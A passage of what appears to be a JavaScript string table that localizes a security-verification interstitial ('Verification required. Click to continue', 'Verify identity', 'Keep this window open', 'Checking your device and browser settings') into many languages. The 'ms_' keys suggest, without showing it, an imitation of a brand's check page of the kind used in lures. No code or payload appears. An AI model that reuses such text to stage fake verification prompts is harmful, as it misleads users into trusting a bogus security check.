\ud544\uc694\ud569\ub2c8\ub2e4. \uacc4\uc18d\ud558\ub824\uba74 \ud074\ub9ad\ud558\uc138\uc694.',hi:'\u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0906\u0935\u0936\u094d\u092f\u0915 \u0939\u0948\u0964 \u091c\u093e\u0930\u0940 \u0930\u0916\u0928\u0947 \u0915\u0947 \u0932\u093f\u090f \u0915\u094d\u0932\u093f\u0915 \u0915\u0930\u0947\u0902\u0964',id:'Verifikasi diperlukan. Klik untuk melanjutkan.',vi:'Y\xeau c\u1ea7u x\xe1c minh. Nh\u1ea5p \u0111\u1ec3 ti\u1ebfp t\u1ee5c.',he:'\u05e0\u05d3\u05e8\u05e9\u05ea \u05d0\u05d9\u05de\u05d5\u05ea. \u05dc\u05d7\u05e5 \u05d5\u05d4\u05de\u05e9\u05da.',fa:'\u062a\u0623\u06cc\u06cc\u062f \u0644\u0627\u0632\u0645 \u0627\u0633\u062a. \u0628\u0631\u0627\u06cc \u0627\u062f\u0627\u0645\u0647 \u06a9\u0644\u06cc\u06a9 \u06a9\u0646\u06cc\u062f.',el:'Απαιτείται επαλήθευση. Κάντε κλικ για συνέχεια.',ms:'Pengesahan diperlukan. Klik untuk teruskan.',bs:'Potrebna je provjera. Kliknite za nastavak.',be:'Неабходна праверка. Націсніце, каб працягнуць.',mk:'Потребна е верификација. Кликнете за да продолжите.',sl:'Potrebno je preverjanje. Kliknite za nadaljevanje.',sq:'Kërkohet verifikim. Kliko për të vazhduar.',is:'Staðfesting þarf. Smelltu til að halda áfram.',ca:'Cal verificació. Feu clic per continuar.',cy:'Angen dilysu. Cliciwch i barhau.',mt:'Meħtieġa verifika. Ikklikkja biex tkompli.',af:'Verifikasie benodig. Klik om voort te gaan.',sw:'Uthibitisho unahitajika. Bonyeza ili uendelee.',tl:'Kailangan ng pag-verify. I-click para magpatuloy.',bn:'যাচাই প্রয়োজন। চালিয়ে যেতে ক্লিক করুন।',ur:'تصدیق ضروری ہے۔ جاری رکھنے کے لیے کلک کریں۔',ne:'प्रमाणीकरण आवश्यक। जारी राख्न क्लिक गर्नुहोस्।',my:'အတည်ပြုချက်လိုသည်။ ဆက်လက်ရန် နှိပ်ပါ။',kk:'Растау қажет. Жалғастыру үшін басыңыз.',az:'Təsdiq tələb olunur. Davam etmək üçün klikləyin.',hy:'Անհրաժեշտ է հաստատում: Շարունակելու համար սեղմեք:',ka:'საჭიროა დადასტურება. გასაგრძელებლად დააწკაპუნეთ.',uz:'Tasdiqlash kerak. Davom etish uchun bosing.',mn:'Баталгаажуулалт шаардлагатай. Үргэлжлүүлэхийн тулд дарна уу.'},
        verifying: {ru:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430...',uk:'\u041f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430...',de:'\u00dcberpr\xfcfung...',fr:'V\xe9rification...',es:'Verificando...',pt:'A verificar...',it:'Verifica in corso...',nl:'Verifi\xebren...',pl:'Weryfikacja...',cs:'Ov\u011b\u0159ov\xe1n\xed...',sk:'Overovanie...',hu:'Ellen\u0151rz\xe9s...',ro:'Verificare...',bg:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430...',hr:'Provjeravanje...',sv:'Verifierar...',da:'Verificerer...',no:'Verifiserer...',fi:'Vahvistetaan...',tr:'Do\u011frulaman\u0131yor...',ar:'\u062c\u0627\u0631\u064a \u0627\u0644\u062a\u062d\u0642\u0642...',zh:'\u9a8c\u8bc1\u4e2d...',ja:'\u78ba\u8a8d\u4e2d...',ko:'\ud655\uc778 \uc911...',hi:'\u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0939\u094b \u0930\u0939\u093e \u0939\u0948...',id:'Memverifikasi...',vi:'\u0110ang x\xe1c minh...',th:'\u0e01\u0e33\u0e25\u0e31\u0e07\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19...',he:'\u05de\u05d0\u05de\u05ea...',fa:'\u062f\u0631 \u062d\u0627\u0644 \u062a\u0623\u06cc\u06cc\u062f...',el:'Επαλήθευση...',ms:'Mengesahkan...',bs:'Provjera...',be:'Праверка...',mk:'Верификација...',sl:'Preverjanje...',sq:'Duke verifikuar...',is:'Staðfesting...',ca:'Verificant...',cy:'Yn gwirio...',mt:'Qed tivverifika...',af:'Verifieer...',sw:'Inathibitisha...',tl:'Nagve-verify...',bn:'যাচাই হচ্ছে...',ur:'تصدیق ہو رہی ہے...',ne:'प्रमाणित गर्दैछ...',my:'အတည်ပြုနေသည်...',kk:'Тексеруде...',az:'Yoxlanılır...',hy:'Ստուգվում է...',ka:'გადამოწმება...',uz:'Tekshirilmoqda...',mn:'Баталгаажуулж байна...'},
        ms_security: {ru:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430 \u0431\u0435\u0437\u043e\u043f\u0430\u0441\u043d\u043e\u0441\u0442\u0438',uk:'\u041f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430 \u0431\u0435\u0437\u043f\u0435\u043a\u0438',de:'Sicherheitspr\xfcfung',fr:'V\xe9rification de s\xe9curit\xe9',es:'Verificaci\xf3n de seguridad',pt:'Verifica\xe7\xe3o de seguran\xe7a',it:'Verifica di sicurezza',nl:'Beveiligingsverificatie',pl:'Weryfikacja bezpiecze\u0144stwa',cs:'Ov\u011b\u0159en\xed zabezpe\u010den\xed',sk:'Overenie bezpe\u010dnosti',hu:'Biztons\xe1gi ellen\u0151rz\xe9s',ro:'Verificare de securitate',bg:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430 \u0437\u0430 \u0441\u0438\u0433\u0443\u0440\u043d\u043e\u0441\u0442',sv:'S\xe4kerhetskontroll',da:'Sikkerhedsbekr\xe6ftelse',no:'Sikkerhetsverifisering',fi:'Turvatarkistus',tr:'G\xfcvenlik do\u011frulamas\u0131',ar:'\u0627\u0644\u062a\u062d\u0642\u0642 \u0627\u0644\u0623\u0645\u0646\u064a',zh:'\u5b89\u5168\u9a8c\u8bc1',ja:'\u30bb\u30ad\u30e5\u30ea\u30c6\u30a3\u78ba\u8a8d',ko:'\ubcf4\uc548 \uc778\uc99d',hi:'\u0938\u0941\u0930\u0915\u094d\u0937\u093e \u0938\u0924\u094d\u092f\u093e\u092a\u0928',id:'Verifikasi keamanan',vi:'X\xe1c minh b\u1ea3o m\u1eadt',th:'\u0e01\u0e32\u0e23\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19\u0e04\u0e27\u0e32\u0e21\u0e1b\u0e25\u0e2d\u0e14\u0e20\u0e31\u0e22',he:'\u05d0\u05d9\u05de\u05d5\u05ea \u05d0\u05d1\u05d8\u05d7\u05d4',fa:'\u062a\u0623\u06cc\u06cc\u062f \u0627\u0645\u0646\u06cc\u062a\u06cc',el:'Επαλήθευση ασφαλείας',ms:'Pengesahan keselamatan',bs:'Sigurnosna provjera',be:'Праверка бяспекі',mk:'Безбедносна проверка',sl:'Varnostno preverjanje',sq:'Verifikimi i sigurisë',is:'Öryggisstaðfesting',ca:'Verificació de seguretat',cy:'Dilysu diogelwch',mt:'Verifika ta\' sigurtà',af:'Sekuriteitsverifikasie',sw:'Uthibitisho wa usalama',tl:'Pag-verify ng seguridad',bn:'নিরাপত্তা যাচাই',ur:'سیکیورٹی تصدیق',ne:'सुरक्षा प्रमाणीकरण',my:'လုံခြုံရေး အတည်ပြုချက်',kk:'Қауіпсіздікті тексеру',az:'Təhlükəsizlik yoxlaması',hy:'Անվտանգության ստուգում',ka:'უსაფრთხოების გადამოწმება',uz:'Xavfsizlik tekshiruvi',mn:'Аюулгүй байдлын баталгаажуулалт'},
        ms_need_verify: {ru:'\u041d\u0430\u043c \u043d\u0435\u043e\u0431\u0445\u043e\u0434\u0438\u043c\u043e \u043f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u044c \u0432\u0430\u0448\u0443 \u043b\u0438\u0447\u043d\u043e\u0441\u0442\u044c, \u043f\u0440\u0435\u0436\u0434\u0435 \u0447\u0435\u043c \u0432\u044b \u043f\u0440\u043e\u0434\u043e\u043b\u0436\u0438\u0442\u0435.',uk:'\u041d\u0430\u043c \u043f\u043e\u0442\u0440\u0456\u0431\u043d\u043e \u043f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0438 \u0432\u0430\u0448\u0443 \u043e\u0441\u043e\u0431\u0443, \u043f\u0435\u0440\u0448 \u043d\u0456\u0436 \u0432\u0438 \u043f\u0440\u043e\u0434\u043e\u0432\u0436\u0438\u0442\u0435.',de:'Wir m\xfcssen Ihre Identit\xe4t best\xe4tigen, bevor Sie fortfahren k\xf6nnen.',fr:'Nous devons v\xe9rifier votre identit\xe9 avant que vous puissiez continuer.',es:'Necesitamos verificar tu identidad antes de que puedas continuar.',pt:'Precisamos de verificar a sua identidade antes de poder continuar.',it:'Dobbiamo verificare la tua identit\xe0 prima che tu possa procedere.',nl:'We moeten uw identiteit verifi\xebren voordat u verder kunt gaan.',pl:'Musimy zweryfikowa\u0107 Twoj\u0105 to\u017csamo\u015b\u0107, zanim b\u0119dziesz m\xf3g\u0142 kontynuowa\u0107.',cs:'Mus\xedme ov\u011b\u0159it va\u0161i toto\u017enost, ne\u017e budete moci pokra\u010dovat.',sv:'Vi m\xe5ste verifiera din identitet innan du kan forts\xe4tta.',da:'Vi skal bekr\xe6fte din identitet, f\xf8r du kan forts\xe6tte.',no:'Vi m\xe5 bekrefte din identitet f\xf8r du kan fortsette.',fi:'Meid\xe4n t\xe4ytyy vahvistaa henkil\xf6llisyytesi ennen kuin voit jatkaa.',tr:'Devam etmeden \xf6nce kimli\u011finizi do\u011frulamamiz gerekiyor.',ar:'\u0646\u062d\u062a\u0627\u062c \u0625\u0644\u0649 \u0627\u0644\u062a\u062d\u0642\u0642 \u0645\u0646 \u0647\u0648\u064a\u062a\u0643 \u0642\u0628\u0644 \u0627\u0644\u0645\u062a\u0627\u0628\u0639\u0629.',zh:'\u5728\u60a8\u7ee7\u7eed\u64cd\u4f5c\u4e4b\u524d\uff0c\u6211\u4eec\u9700\u8981\u9a8c\u8bc1\u60a8\u7684\u8eab\u4efd\u3002',ja:'\u7d9a\u3051\u308b\u524d\u306b\u3001\u304a\u5ba2\u69d8\u306e\u8eab\u5143\u3092\u78ba\u8a8d\u3059\u308b\u5fc5\u8981\u304c\u3042\u308a\u307e\u3059\u3002',ko:'\uacc4\uc18d\ud558\ub824\uba74 \uc2e0\uc6d0\uc744 \ud655\uc778\ud574\uc57c \ud569\ub2c8\ub2e4.',hi:'\u0906\u0917\u0947 \u092c\u0922\u093c\u0928\u0947 \u0938\u0947 \u092a\u0939\u0932\u0947 \u0939\u092e\u0947\u0902 \u0906\u092a\u0915\u0940 \u092a\u0939\u091a\u093e\u0928 \u0938\u0924\u094d\u092f\u093e\u092a\u093f\u0924 \u0915\u0930\u0928\u0940 \u0939\u094b\u0917\u0940\u0964',id:'Kami perlu memverifikasi identitas Anda sebelum Anda dapat melanjutkan.',vi:'Chúng tôi c\u1ea7n x\xe1c minh danh t\xednh c\u1ee7a b\u1ea1n tr\u01b0\u1edbc khi ti\u1ebfp t\u1ee5c.',he:'\u05e2\u05dc\u05d9\u05e0\u05d5 \u05dc\u05d0\u05de\u05ea \u05d0\u05ea \u05d6\u05d4\u05d5\u05ea\u05da \u05dc\u05e4\u05e0\u05d9 \u05e9\u05ea\u05de\u05e9\u05d9\u05da.',fa:'\u0628\u0631\u0627\u06cc \u0627\u062f\u0627\u0645\u0647\uc548, \u0628\u0627\u06cc\u062f \u0647\u0648\u06cc\u062a \u0634\u0645\u0627 \u0631\u0627 \u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u0645.',el:'Πρέπει να επαληθεύσουμε την ταυτότητά σας πριν συνεχίσετε.',ms:'Kami perlu mengesahkan identiti anda sebelum anda boleh meneruskan.',bs:'Moramo provjeriti vaš identitet prije nastavka.',be:'Нам трэба праверыць вашу асобу, перш чым вы зможаце працягнуць.',mk:'Треба да ја потврдиме вашата идентитет пред да продолжите.',sl:'Pred nadaljevanjem moramo preveriti vašo identiteto.',sq:'Duhet të verifikojmë identitetin tuaj para se të vazhdoni.',is:'Við þurfum að staðfesta auðkenni þitt áður en þú getur haldið áfram.',ca:'Cal que verifiquem la vostra identitat abans de continuar.',cy:'Mae angen i ni ddilysu eich hunaniaeth cyn y gallwch barhau.',mt:'Irridu nivverifikaw l-identità tiegħek qabel ma tkompli.',af:'Ons moet u identiteit verifieer voordat u kan voortgaan.',sw:'Tunahitaji kuthibitisha utambulisho wako kabla ya kuendelea.',tl:'Kailangan naming i-verify ang iyong pagkakakilanlan bago ka magpatuloy.',bn:'চালিয়ে যাওয়ার আগে আমাদের আপনার পরিচয় যাচাই করতে হবে।',ur:'جاری رکھنے سے پہلے ہمیں آپ کی شناخت تصدیق کرنی ہوگی۔',ne:'जारी राख्नु अघि हामीले तपाईंको पहिचान प्रमाणित गर्नुपर्छ।',my:'ဆက်လက်မဆောင်ရွက်မီ သင်၏ Identity ကို အတည်ပြုရမည်။',kk:'Жалғастырар алдында біз сіздің жеке басыңызды тексеруіміз керек.',az:'Davam etməzdən əvvəl sizin şəxsiyyətinizi yoxlamalıyıq.',hy:'Մինչ շարունակելը մենք պետք է ստուգենք ձեր ինքնությունը:',ka:'გაგრძელებამდე უნდა გადავამოწმოთ თქვენი ვინაობა.',uz:'Davom etishdan oldin shaxsingizni tekshirishimiz kerak.',mn:'Үргэлжлүүлэхийн өмнө таны таних тэмдгийг баталгаажуулах хэрэгтэй.'},
        ms_checking: {ru:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430 \u0443\u0441\u0442\u0440\u043e\u0439\u0441\u0442\u0432\u0430 \u0438 \u043d\u0430\u0441\u0442\u0440\u043e\u0435\u043a \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430\u2026',uk:'\u041f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430 \u043f\u0440\u0438\u0441\u0442\u0440\u043e\u044e \u0456 \u043d\u0430\u043b\u0430\u0448\u0442\u0443\u0432\u0430\u043d\u044c \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430\u2026',de:'Ger\xe4t und Browser-Einstellungen werden \xfcberpr\xfcft\u2026',fr:'V\xe9rification de votre appareil et des param\xe8tres du navigateur\u2026',es:'Comprobando la configuraci\xf3n de tu dispositivo y navegador\u2026',pt:'A verificar o dispositivo e as defini\xe7\xf5es do browser\u2026',it:'Verifica del dispositivo e delle impostazioni del browser\u2026',nl:'Uw apparaat en browserinstellingen worden gecontroleerd\u2026',pl:'Sprawdzanie urz\u0105dzenia i ustawie\u0144 przegladarki\u2026',cs:'Kontrola za\u0159\xedzen\xed a nastaven\xed prohl\xede\u010de\u010de\u2026',sv:'Kontrollerar enhet och webbl\xe4sarinst\xe4llningar\u2026',da:'Kontrollerer enhed og browser-indstillinger\u2026',no:'Sjekker enhet og nettleserinnstillinger\u2026',fi:'Tarkistetaan laite ja selainasetukset\u2026',tr:'Cihaz\u0131n\u0131z ve taray\u0131c\u0131 ayarlar\u0131n\u0131z kontrol ediliyor\u2026',ar:'\u062c\u0627\u0631\u064a \u0641\u062d\u0635 \u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u062c\u0647\u0627\u0632 \u0648\u0627\u0644\u0645\u062a\u0635\u0641\u062d\u2026',zh:'\u6b63\u5728\u68c0\u67e5\u8bbe\u5907\u548c\u6d4f\u89c8\u5668\u8bbe\u7f6e\u2026',ja:'\u30c7\u30d0\u30a4\u30b9\u3068\u30d6\u30e9\u30a6\u30b6\u8a2d\u5b9a\u3092\u78ba\u8a8d\u4e2d\u2026',ko:'\uc7a5\uce58 \ubc0f \ube0c\ub77c\uc6b0\uc800 \uc124\uc815 \ud655\uc778 \uc911\u2026',hi:'\u0906\u092a\u0915\u0947 \u0921\u093f\u0935\u093e\u0907\u0938 \u0914\u0930 \u092c\u094d\u0930\u093e\u0909\u0938\u0930 \u0938\u0947\u091f\u093f\u0902\u0917\u094d\u0938 \u091c\u093e\u0901\u091a\u0940 \u091c\u093e \u0930\u0939\u0940 \u0939\u0948\u0902\u2026',id:'Memeriksa perangkat dan pengaturan browser\u2026',vi:'\u0110ang ki\u1ec3m tra thi\u1ebft b\u1ecb v\xe0 c\xe0i \u0111\u1eb7t tr\xecnh duy\u1ec7t\u2026',he:'\u05d1\u05d5\u05d3\u05e7 \u05d0\u05ea \u05d4\u05d4\u05d2\u05d3\u05e8\u05d5\u05ea \u05d4\u05de\u05db\u05e9\u05d9\u05e8 \u05d5\u05d4\u05d3\u05e4\u05d3\u05e4\u05df\u2026',fa:'\u062f\u0631 \u062d\u0627\u0644 \u0628\u0631\u0631\u0633\u06cc \u062f\u0633\u062a\u06af\u0627\u0647 \u0648 \u062a\u0646\u0638\u06cc\u0645\u0627\u062a \u0645\u0631\u0648\u0631\u06af\u0631\u2026',el:'Έλεγχος συσκευής και ρυθμίσεων προγράμματος περιήγησης…',ms:'Menyemak peranti dan tetapan pelayar…',bs:'Provjera uređaja i postavki preglednika…',be:'Праверка прылады і настроек браўзера…',mk:'Проверка на уредот и поставките на прелистувачот…',sl:'Preverjanje naprave in nastavitev brskalnika…',sq:'Duke kontrolluar pajisjen dhe cilësimet e shfletuesit…',is:'Athuga tæki og stillingarnar…',ca:'Comprovant el dispositiu i la configuració del navegador…',cy:'Gwirio\'r ddyfais a gosodiadau\'r porwr…',mt:'Qed jiċċekkja l-apparat u s-settings tal-brawżer…',af:'Gaan toestellinstellings en blaaierinstellings na…',sw:'Inakagua kifaa na mipangilio ya kivinjari…',tl:'Sinusuri ang device at mga setting ng browser…',bn:'ডিভাইস ও ব্রাউজার সেটিং পরীক্ষা করা হচ্ছে…',ur:'ڈیوائس اور براؤزر سیٹنگز چیک ہو رہی ہیں…',ne:'यन्त्र र ब्राउजर सेटिङहरू जाँच गर्दैछ…',my:'စက်ပစ္စည်းနှင့် ဘရောင်ဇာ ဆက်တင်များ စစ်ဆေးနေသည်…',kk:'Құрылғы мен шолғыш параметрлері тексерілуде…',az:'Cihaz və brauzer parametrləri yoxlanılır…',hy:'Ստուգվում են սարքի և դիտարկիչի կարգավորումները…',ka:'მოწყობილობისა და ბრაუზერის პარამეტრების შემოწმება…',uz:'Qurilma va brauzer sozlamalari tekshirilmoqda…',mn:'Төхөөрөмж болон хөтчийн тохиргоог шалгаж байна…'},
        ms_verify_btn: {ru:'\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u044c \u043b\u0438\u0447\u043d\u043e\u0441\u0442\u044c',uk:'\u041f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0438 \u043e\u0441\u043e\u0431\u0443',de:'Identit\xe4t best\xe4tigen',fr:'V\xe9rifier l\u2019identit\xe9',es:'Verificar identidad',pt:'Verificar identidade',it:'Verifica identit\xe0',nl:'Identiteit verifi\xebren',pl:'Zweryfikuj to\u017csamo\u015b\u0107',cs:'Ov\u011b\u0159it identitu',sk:'Overi\u0165 identitu',hu:'Azonoss\xe1g ellen\u0151rz\xe9se',ro:'Verific\u0103 identitatea',bg:'\u041f\u043e\u0442\u0432\u044a\u0440\u0434\u0438 \u0441\u0430\u043c\u043e\u043b\u0438\u0447\u043d\u043e\u0441\u0442\u0442\u0430',sv:'Verifiera identitet',da:'Bekr\xe6ft identitet',no:'Bekreft identitet',fi:'Vahvista identiteetti',tr:'Kimli\u011fi do\u011frula',ar:'\u062a\u062d\u0642\u0642 \u0645\u0646 \u0627\u0644\u0647\u0648\u064a\u0629',zh:'\u9a8c\u8bc1\u8eab\u4efd',ja:'\u8eab\u5143\u3092\u78ba\u8a8d\u3059\u308b',ko:'\uc2e0\uc6d0 \ud655\uc778',hi:'\u092a\u0939\u091a\u093e\u0928 \u0938\u0924\u094d\u092f\u093e\u092a\u093f\u0924 \u0915\u0930\u0947\u0902',id:'Verifikasi identitas',vi:'X\xe1c minh danh t\xednh',he:'\u05d0\u05de\u05ea \u05d0\u05ea \u05d4\u05d6\u05d4\u05d5\u05ea',fa:'\u0647\u0648\u06cc\u062a \u0631\u0627 \u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u062f',el:'Επαλήθευση ταυτότητας',ms:'Sahkan identiti',bs:'Potvrdi identitet',be:'Пацвердзіць асобу',mk:'Потврди идентитет',sl:'Potrdi identiteto',sq:'Verifikoni identitetin',is:'Staðfesta auðkenni',ca:'Verifica identitat',cy:'Dilysu hunaniaeth',mt:'Ivverifika l-identità',af:'Bevestig identiteit',sw:'Thibitisha utambulisho',tl:'I-verify ang pagkakakilanlan',bn:'পরিচয় যাচাই করুন',ur:'شناخت تصدیق کریں',ne:'पहिचान प्रमाणित गर्नुहोस्',my:'Identity အတည်ပြုပါ',kk:'Жеке басыңызды растаңыз',az:'Kimliyi təsdiqlə',hy:'Հաստատել ինքնությունը',ka:'ვინაობის გადამოწმება',uz:'Shaxsni tasdiqlash',mn:'Таних тэмдгийг баталгаажуулах'},
        ms_verify_you: {ru:'\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0435 \u0441\u0432\u043e\u044e \u043b\u0438\u0447\u043d\u043e\u0441\u0442\u044c',uk:'\u041f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0456\u0442\u044c \u0441\u0432\u043e\u044e \u043e\u0441\u043e\u0431\u0443',de:'Best\xe4tigen Sie Ihre Identit\xe4t',fr:'V\xe9rifiez votre identit\xe9',es:'Verifica tu identidad',pt:'Verifique a sua identidade',it:'Verifica la tua identit\xe0',nl:'Verifieer uw identiteit',pl:'Zweryfikuj swoj\u0105 to\u017csamo\u015b\u0107',cs:'Ov\u011b\u0159te svou identitu',sk:'Overte svoju identitu',hu:'Ellen\u0151rizze kil\xe9t\xe9t',ro:'Verific\u0103-\u021bi identitatea',bg:'\u041f\u043e\u0442\u0432\u044a\u0440\u0434\u0435\u0442\u0435 \u0432\u0430\u0448\u0430\u0442\u0430 \u0441\u0430\u043c\u043e\u043b\u0438\u0447\u043d\u043e\u0441\u0442',sv:'Verifiera din identitet',da:'Bekr\xe6ft din identitet',no:'Bekreft din identitet',fi:'Vahvista henkil\xf6llisyytesi',tr:'Kimli\u011finizi do\u011frulay\u0131n',ar:'\u062a\u062d\u0642\u0642 \u0645\u0646 \u0647\u0648\u064a\u062a\u0643',zh:'\u9a8c\u8bc1\u60a8\u7684\u8eab\u4efd',ja:'\u3054\u81ea\u8eab\u3092\u78ba\u8a8d\u3057\u3066\u304f\u3060\u3055\u3044',ko:'\uc2e0\uc6d0\uc744 \ud655\uc778\ud558\uc138\uc694',hi:'\u0905\u092a\u0928\u0940 \u092a\u0939\u091a\u093e\u0928 \u0938\u0924\u094d\u092f\u093e\u092a\u093f\u0924 \u0915\u0930\u0947\u0902',id:'Verifikasi identitas Anda',vi:'X\xe1c minh danh t\xednh c\u1ee7a b\u1ea1n',he:'\u05d0\u05de\u05ea \u05d0\u05ea \u05d4\u05d6\u05d4\u05d5\u05ea \u05e9\u05dc\u05da',fa:'\u0647\u0648\u06cc\u062a \u062e\u0648\u062f \u0631\u0627 \u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u062f',el:'Επαληθεύστε ότι είστε εσείς',ms:'Sahkan bahawa anda',bs:'Potvrdite da ste vi',be:'Пацвердзіце, што гэта вы',mk:'Потврдете дека сте вие',sl:'Potrdite, da ste vi',sq:'Konfirmoni që jeni ju',is:'Staðfestu að þetta sért þú',ca:'Verifiqueu que sou vós',cy:'Cadarnhewch mai chi yw hi',mt:'Ivverifika li int int',af:'Bevestig dat dit u is',sw:'Thibitisha kwamba ni wewe',tl:'I-verify na ikaw ito',bn:'নিশ্চিত করুন আপনিই এটি',ur:'تصدیق کریں کہ یہ آپ ہیں',ne:'पुष्टि गर्नुहोस् कि यो तपाईं हुनुहुन्छ',my:'ဤသည် သင်ဖြစ်ကြောင်း အတည်ပြုပါ',kk:'Бұл сіз екеніңізді растаңыз',az:'Bunun siz olduğunuzu təsdiqləyin',hy:'Հաստատեք, որ դա դուք եք',ka:'დაადასტურეთ, რომ ეს თქვენ ბრძანდებით',uz:'Bu siz ekanligingizni tasdiqlang',mn:'Энэ та мөн гэдгийг баталгаажуулна уу'},
        ms_keep_open: {ru:'\u041d\u0435 \u0437\u0430\u043a\u0440\u044b\u0432\u0430\u0439\u0442\u0435 \u044d\u0442\u043e \u043e\u043a\u043d\u043e',uk:'\u041d\u0435 \u0437\u0430\u043a\u0440\u0438\u0432\u0430\u0439\u0442\u0435 \u0446\u0435 \u0432\u0456\u043a\u043d\u043e',de:'Lassen Sie dieses Fenster ge\xf6ffnet',fr:'Gardez cette fen\xeatre ouverte',es:'Mantén esta ventana abierta',pt:'Mantenha esta janela aberta',it:'Tieni questa finestra aperta',nl:'Houd dit venster open',pl:'Zachowaj to okno otwarte',cs:'Ponechte toto okno otev\u0159en\xe9',sk:'Nechajte toto okno otvorené',hu:'Tartsa nyitva ezt az ablakot',ro:'P\u0103stra\u021bi aceast\u0103 fereastr\u0103 deschis\u0103',bg:'\u041e\u0441\u0442\u0430\u0432\u0435\u0442\u0435 \u0442\u043e\u0437\u0438 \u043f\u0440\u043e\u0437\u043e\u0440\u0435\u0446 \u043e\u0442\u0432\u043e\u0440\u0435\u043d',sv:'H\xe5ll det h\xe4r f\xf6nstret \xf6ppet',da:'Hold dette vindue \xe5bent',no:'Hold dette vinduet \xe5pent',fi:'Pidä tämä ikkuna auki',tr:'Bu pencereyi a\xe7\u0131k b\u0131rak\u0131n',ar:'\u0627\u062a\u0631\u0643 \u0647\u0630\u0647 \u0627\u0644\u0646\u0627\u0641\u0630\u0629 \u0645\u0641\u062a\u0648\u062d\u0629',zh:'\u4fdd\u6301\u6b64\u7a97\u53e3\u6253\u5f00',ja:'\u3053\u306e\u30a6\u30a3\u30f3\u30c9\u30a6\u3092\u958b\u3044\u305f\u307e\u307e\u306b\u3057\u3066\u304f\u3060\u3055\u3044',ko:'\uc774 \ucc3d\uc744 \uc5f4\uc5b4\ub450\uc138\uc694',hi:'\u0907\u0938 \u0935\u093f\u0902\u0921\u094b \u0915\u094b \u0916\u0941\u0932\u093e \u0930\u0916\u0947\u0902',id:'Biarkan jendela ini tetap terbuka',vi:'Gi\u1eef c\u1eeda s\u1ed5 n\xe0y m\u1edf',he:'\u05d4\u05e9\u05d0\u05e8 \u05d7\u05dc\u05d5\u05df \u05d6\u05d4 \u05e4\u05ea\u05d5\u05d7',fa:'\u0627\u06cc\u0646 \u067e\u0646\u062c\u0631\u0647 \u0631\u0627 \u0628\u0627\u0632 \u0646\u06af\u0647 \u062f\u0627\u0631\u06cc\u062f',el:'Κρατήστε αυτό το παράθυρο ανοιχτό',ms:'Biarkan tetingkap ini terbuka',bs:'Ostavite ovaj prozor otvorenim',be:'Пакіньце гэтае акно адчыненым',mk:'Оставете го овој прозорец отворен',sl:'Pustite to okno odprto',sq:'Lëreni këtë dritare të hapur',is:'Hafðu þennan glugga opinn',ca:'Deixeu aquesta finestra oberta',cy:'Cadwch y ffenestr hon yn agored',mt:'Ibqa\' din it-tieqa miftuħa',af:'Hou hierdie venster oop',sw:'Acha dirisha hili wazi',tl:'Panatilihing bukas ang window na ito',bn:'এই উইন্ডোটি খোলা রাখুন',ur:'یہ ونڈو کھلی رکھیں',ne:'यो विन्डो खुला राख्नुहोस्',my:'ဤဝင်းဒိုးကို ဖွင့်ထားပါ',kk:'Бұл терезені ашық қалдырыңыз',az:'Bu pəncərəni açıq saxlayın',hy:'Բաց պահեք այս պատուհանը',ka:'ეს ფანჯარა გახსნილი დატოვეთ',uz:'Bu oynani ochiq qoldiring',mn:'Энэ цонхыг нээлттэй байлгана уу'},
        ms_almost: {ru:'\u041f\u043e\u0447\u0442\u0438 \u0433\u043e\u0442\u043e\u0432\u043e',uk:'\u041c\u0430\u0439\u0436\u0435 \u0433\u043e\u0442\u043e\u0432\u043e',de:'Fast fertig',fr:'Presque pr\xeat',es:'Casi listo',pt:'Quase pronto',it:'Quasi pronto',nl:'Bijna klaar',pl:'Prawie gotowe',cs:'T\xe9m\u011b\u0159 hotovo',sk:'Takmer hotov\xe9',hu:'Majdnem k\xe9sz',ro:'Aproape gata',bg:'\u0421\u043a\u043e\u0440\u043e \u0433\u043e\u0442\u043e\u0432\u043e',sv:'N\xe4stan klart',da:'N\xe6sten klar',no:'Nesten klar',fi:'Melkein valmis',tr:'Neredeyse haz\u0131r',ar:'\u062c\u0627\u0647\u0632 \u062a\u0642\u0631\u064a\u0628\u0627\u064b',zh:'\u5373\u5c06\u5b8c\u6210',ja:'\u3082\u3046\u5c11\u3057\u3067\u3059',ko:'\uac70\uc758 \ub2e4 \ub418\uc5c8\uc5b4\uc694',hi:'\u0932\u0917\u092d\u0917 \u0924\u0948\u092f\u093e\u0930',id:'Hampir selesai',vi:'S\u1eafp xong',he:'\u05db\u05de\u05e2\u05d8 \u05de\u05d5\u05db\u05df',fa:'\u062a\u0642\u0631\u06cc\u0628\u0627\u064b \u0622\u0645\u0627\u062f\u0647 \u0627\u0633\u062a',el:'Σχεδόν έτοιμο',ms:'Hampir siap',bs:'Skoro gotovo',be:'Амаль гатова',mk:'Скоро готово',sl:'Skoraj pripravljeno',sq:'Gati',is:'Næstum tilbúinn',ca:'Quasi llest',cy:'Bron yn barod',mt:'Kważi lest',af:'Amper klaar',sw:'Karibu tayari',tl:'Halos tapos na',bn:'প্রায় হয়ে গেছে',ur:'تقریباً تیار',ne:'लगभग तयार',my:'နီးပါးပြီးသွားပြီ',kk:'Дайын болу алдында',az:'Az qaldı',hy:'Գրեթե պատրաստ',ka:'თითქმის 